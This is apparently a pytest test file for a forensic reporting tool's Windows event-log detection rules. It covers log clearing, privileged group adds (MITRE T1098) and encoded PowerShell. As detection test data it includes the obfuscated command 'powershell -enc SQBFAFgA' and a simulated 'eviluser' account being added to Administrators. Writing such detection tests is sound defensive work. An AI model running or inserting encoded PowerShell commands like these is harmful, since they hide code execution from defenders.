    assert rule(build(channel), DetectionConfig()), f"{name}: correct channel should match"
    assert rule(build(_WRONG_CHANNEL), DetectionConfig()) == [], \
        f"{name}: a reused EventID in a wrong channel must NOT match"
    assert rule(build(""), DetectionConfig()) == [], \
        f"{name}: an event with no channel must NOT match"


def test_channel_gate_stats_counts_dropped_events() -> None:
    """The channel gate tallies events dropped for a wrong / missing channel so
    the report can disclose them (never silently)."""
    from dfir_reporter.detections.rules import channel_gate_stats, reset_channel_gate_stats

    reset_channel_gate_stats()
    detect_log_clearing([ev(1102, channel=_WRONG_CHANNEL), ev(1102, channel="")],
                        DetectionConfig())
    stats = channel_gate_stats()
    assert stats["wrong_channel"] == 1 and stats["no_channel"] == 1


# --- privileged group add without a creation -------------------------------- #
def test_existing_account_added_to_admins_is_medium() -> None:
    from dfir_reporter.detections.rules import detect_privileged_group_add

    added = _added(0, "S-1-5-21-1-2-3-1001", "ACME\\helpdesk", "Administrators", _ADMINS_SID)
    findings = detect_privileged_group_add([added], DetectionConfig(lang="en"))
    assert len(findings) == 1
    assert findings[0].severity is Severity.MEDIUM
    assert findings[0].mitre_techniques == ["T1098"]
    assert "ACME\\helpdesk → Administrators" in findings[0].description


def test_users_group_add_is_not_a_privileged_add() -> None:
    from dfir_reporter.detections.rules import detect_privileged_group_add

    added = _added(0, "S-1-5-21-1-2-3-1001", "bob", "Users", _USERS_SID)
    assert detect_privileged_group_add([added], DetectionConfig()) == []


def test_create_then_add_is_left_to_the_correlation_rule() -> None:
    from dfir_reporter.detections.rules import detect_privileged_group_add

    created = _created(0, "S-1-5-21-1-2-3-1105", "eviluser")
    added = _added(2, "S-1-5-21-1-2-3-1105", "-", "Administrators", _ADMINS_SID)
    assert detect_privileged_group_add([created, added], DetectionConfig()) == []
    findings = run_all_detections([created, added], DetectionConfig())
    assert len([f for f in findings if "T1098" in f.mitre_techniques]) == 1  # no double report


def test_add_long_after_creation_is_a_separate_escalation() -> None:
    from dfir_reporter.detections.rules import detect_privileged_group_add

    created = _created(0, "S-1-5-21-1-2-3-1105", "eviluser")
    added = _added(600, "S-1-5-21-1-2-3-1105", "-", "Administrators", _ADMINS_SID)
    assert len(detect_privileged_group_add([created, added], DetectionConfig())) == 1


def test_powershell_enc_keyword_does_not_match_encoding() -> None:
    """"-enc" is the -EncodedCommand abbreviation; "-Encoding utf8" (Out-File,
    Set-Content) is ordinary script text and must not raise a HIGH finding."""
    from datetime import datetime, timezone

    from dfir_reporter.detections.engine import DetectionConfig, run_all_detections
    from dfir_reporter.models import TimelineEvent

    def block(text: str) -> TimelineEvent:
        return TimelineEvent(
            timestamp=datetime(2026, 3, 1, 9, tzinfo=timezone.utc), source_artifact="EventLog",
            host="WS1", event_type="PowerShell ScriptBlock", event_id=4104, description="",
            raw={"Channel": "Microsoft-Windows-PowerShell/Operational",
                 "Payload": '{"EventData": {"ScriptBlockText": "' + text + '"}}'})

    def fires(text: str) -> bool:
        return any("PowerShell" in f.title for f in run_all_detections(
            [block(text)], DetectionConfig(lang="en")) if not f.benign_reason)

    assert not fires("Out-File -FilePath C:/t.txt -Encoding utf8")
    assert fires("powershell -enc SQBFAFgA")
    assert fires("powershell -EncodedCommand SQBFAFgA")


def test_fresh_install_defaultuser0_does_not_make_it_privileged() -> None:
    """Windows' first sign-in adds the temporary defaultuser0 to Administrators;
    the first real user only joins Users. Not a HIGH "privileged group" finding,
    but the new user is still listed (LOW). A real admin add stays HIGH."""
    setup = _created(0, "S-1-5-21-1-2-3-1000", "defaultuser0")
    setup_admin = _added(1, "S-1-5-21-1-2-3-1000", "-", "Administrators", _ADMINS_SID)
    user = _created(2, "S-1-5-21-1-2-3-1001", "user")
    user_users = _added(3, "S-1-5-21-1-2-3-1001", "-", "Users", _USERS_SID)
    findings = detect_account_creation_and_group_add(
        [setup, setup_admin, user, user_users], DetectionConfig())
    assert len(findings) == 1 and findings[0].severity is Severity.LOW
    user_admin = _added(4, "S-1-5-21-1-2-3-1001", "-", "Administrators", _ADMINS_SID)
    findings = detect_account_creation_and_group_add(
        [setup, setup_admin, user, user_users, user_admin], DetectionConfig())
    assert findings[0].severity is Severity.HIGH
